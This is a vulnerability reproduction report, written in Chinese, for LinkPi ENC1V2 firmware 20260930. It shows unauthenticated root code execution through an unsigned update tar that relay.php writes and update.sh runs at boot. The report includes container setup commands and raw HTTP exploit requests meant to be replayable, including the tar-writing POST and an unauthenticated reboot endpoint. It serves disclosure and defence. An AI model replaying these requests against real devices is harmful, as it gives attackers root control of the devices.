# VULN-update-unsigned-tar-runonce-rce —— LinkPi ENC1V2 20260930 未验签升级包 `update.sh` 解包执行（relay 写 `/link/update/payload.tar` → `tar -xof` + `runOnce.sh`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V2（HiSilicon HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`）
- 组件：`/link/shell/update.sh` + `relay.php conf/saveConfigFile`（写 `/link/update/`）
- 根因：
  - `update.sh` 对 `/link/update/` 里的升级包不做签名/哈希校验，直接 `tar -xof ... -C /` 并执行包内 `link/shell/runOnce.sh`。
  - 未认证 `relay.php conf/saveConfigFile` 能把任意 tar 写到 `/link/update/payload.tar`（该目录 0777），无需上传接口。
- 触发：未认证 `POST /link/relay.php conf/saveConfigFile` 写 `/link/update/payload.tar`（USTAR 包，含 `link/shell/runOnce.sh` 0777，命令写 `id > /link/config/upd_<x>.txt` 并带 nonce）→ `update.sh` 被触发（真机：重启后 init.sh 第 5 行）。
- 可观察现象（实测）：
  - `relay.php` 写 tar 返回 `{"result":"OK"}`。
  - watcher 执行 update.sh 后 `GET /config/upd_013d6703.txt` 返回 `uid=0(root)` 与 `nonce=RV-...`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-update-unsigned-tar-runonce-rce.pcap`（152 帧，sha256 `82bc90e51b2f7bf8cd0706d430a3c896de3fa5f885287a67be958c2372cb2d25`）、`poc/VULN-update-unsigned-tar-runonce-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 5 行每次启动执行 `/link/shell/update.sh`（root）。因此真机路径：未认证写 `/link/update/<file>` → 设备重启 → 开机 update.sh `mv` 成 `update.tar` → `tar -xof ... -C /` → `runOnce.sh` 执行。未认证重启入口 `relay.php system/systemReboot` 可达（200 success），但容器无 CAP_SYS_BOOT，未实测重启。
- 前提：`/link/update` 为空（出厂状态；有残留文件时 `mv` 可能报错但不影响 `need_upt=true`，下游 `tar -xof /link/update/update.tar` 仍执行）。
- 本实验容器内：镜像只起 php-fpm/nginx，不走 vendor init.sh。用容器内 watcher（docker exec）等待 `/link/update` 非空后按 init.sh 第 5 行执行 `. /etc/profile; sh /link/shell/update.sh`。镜像未改。
- update.sh 的其它副作用（容器内已观察）：`cp -rd /link/config /tmp/history_config`、`tar -xof … -C /`、`rm /link/update/*`、可选 `healConf.php`；执行后 `/link/shell/runOnce.sh` 被 update.sh 自己 `rm`。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v2-20260930.zip`（83,712,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1v2-20260930.zip`，
  Last-Modified 2026-10-10 07:38:28 GMT）
  - zip sha256：`c7f526e19e5e79cf2f6aaa89d0880142167c038af1cc20db609c8ba6eeb9bee3`
  - `rootfs.img`（UBI 镜像，101,842,944 字节，UBIFS 卷号 1277363997）sha256：`5dfff74026e447b14f2ad2fe21a65d1683413b1f10ee90a90ee37423bda15eed`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.img`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=304, files=1961, exec=829, links=1555；
    ubireader 在非 root 下提取为 0644）。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI / AHD01 20260930 逐字节一致；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 与 ENC1 20260930 的关系：整棵 rootfs 逐字节比对，**只有 9 处差异**，全是机型配置/数据：
    `link/config/config.json`、`link/config/default/{config,group,hardware}.json`、`link/config/fac`、
    `link/config/gpio.json`、`link/config/group.json`、`link/config/hardware.json`，
    以及仅 ENC1V2 才有的 `link/config/misc/remote/{remote,remods,remfea}.json`；
    `/link/bin`、`/link/shell`（app.sh/gpio.sh/init.sh）、`/link/webflex`、`/usr/nginx`、`/usr/php`、`/bin`
    与 ENC1 逐字节一致，芯片同为 HI3520DV400。
- **镜像**：`linkpi-enc1v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（uClibc，`/lib/ld-uClibc.so.0`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.20.2（uClibc），
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 机型配置：`group.json` `type`=ENC1V2；`hardware.json` `fac`=V2、`model`=ENC1V2、
     `function.button`=false、`function.remote`=true（ENC1 为 button=true / remote=false）；
     `config.json` 的 `output.ui`=false（ENC1 为 true）；`gpio.json` 多出若干 GPIO 条目；
     新增 `link/config/misc/remote/*.json`（遥控器按键映射）。`hardware.json` 的 `gpio` 段与 ENC1 相同
     （`type=himm`、`mux=himm 0x120F0104 0x0`）。
  2. 二进制/脚本/PHP 逐字节一致 → 20 条 VULN 根因原样存在；`service.json` 与 ENC1 相同
     （telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false）。
  3. 本轮 20 条 VULN 全部 PASS（无平台差异导致的 FAIL）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `/link/update` 非空后执行 `update.sh` 的 watcher（等价于重启后 init.sh 第 5 行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v2_20260930 linkpi-enc1v2:20260930
PORT=$(docker port linkpi_enc1v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc1v2_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do [ -n "$(ls -A /link/update 2>/dev/null)" ] && break; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/update.sh > /tmp/update.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-update-unsigned-tar-runonce-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-update-unsigned-tar-runonce-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/upd_013d6703.txt` | 404 | 153 |
| 42 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /config/upd_013d6703.txt` | 404 | 153 |
| 69 | `GET /config/upd_013d6703.txt` | 404 | 153 |
| 81 | `GET /config/upd_013d6703.txt` | 404 | 153 |
| 93 | `GET /config/upd_013d6703.txt` | 404 | 153 |
| 105 | `GET /config/upd_013d6703.txt` | 404 | 153 |
| 117 | `GET /config/upd_013d6703.txt` | 200 | 73 |
| 129 | `GET /config/upd_src_9fbd9cbf.txt` | 200 | 3150 |
| 145 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e2896dca92755a1a91fc3b59
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=00583ef8cb227e41eed4775824f14f6e; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/upd_<hex>.txt` → 404

```http
GET /config/upd_013d6703.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e2896dca92755a1a91fc3b59
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `update/payload.tar`（无签名校验）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 60276
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e2896dca92755a1a91fc3b59
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "update/payload.tar", "data": "link/shell/runOnce.sh\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u00…（后续 60016 字节省略）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：body 共 60 276 字节：`data` 是把 USTAR tar（含 `link/shell/runOnce.sh`，mode 0777）按 JSON 字符串转义后的内容（`\u0000` 是 tar 的 NUL 填充）。完整构造见 `poc/VULN-update-unsigned-tar-runonce-rce.py` 的 `build_tar()`。

### 第 4 步：读回：`GET /config/upd_<hex>.txt` → `uid=0(root)` + `nonce=…`（init.sh 第 5 行 `update.sh` 解包 tar 并执行 `runOnce.sh`）

```http
GET /config/upd_013d6703.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e2896dca92755a1a91fc3b59
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
nonce=RV-e2896dca92755a1a91fc3b59
```

注：容器内 `update.sh` 由启动流程/watcher 触发（PoC 用 docker exec 等价模拟），无额外 HTTP 请求。

### 第 5 步：来源：`GET /config/upd_src_<hex>.txt`

```http
GET /config/upd_src_9fbd9cbf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e2896dca92755a1a91fc3b59
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 160011AC:0050 0141A8C0:BB04 01 00000000:00000000 00:00000000 00000000     0        0 453156971 1 00000000ce388fbc 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-update-unsigned-tar-runonce-rce.pcap`：**152 帧**；sha256 `82bc90e51b2f7bf8cd0706d430a3c896de3fa5f885287a67be958c2372cb2d25`
- nonce：`RV-e2896dca92755a1a91fc3b59`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57274`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/upd_013d6703.txt -> 404 before trigger: HTTP 404` |
| PASS | `tar: built USTAR with link/shell/runOnce.sh (mode 0777), 10240 bytes, ASCII/JSON-safe: 10240 bytes` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/update/payload.tar: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `verify: GET /config/upd_013d6703.txt -> uid=0(root) (update.sh tar extraction + runOnce.sh): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)\nnonce=RV-e2896dca92755a1a91fc3b59'` |
| PASS | `nonce: probe output carries the run nonce: nonce=RV-e2896dca92755a1a91fc3b59` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.22', 80, '192.168.65.1', 47876)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径（容器无法 reboot）。
- 末尾 `healConf.php` 分支。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-update-unsigned-tar-runonce-rce.md`
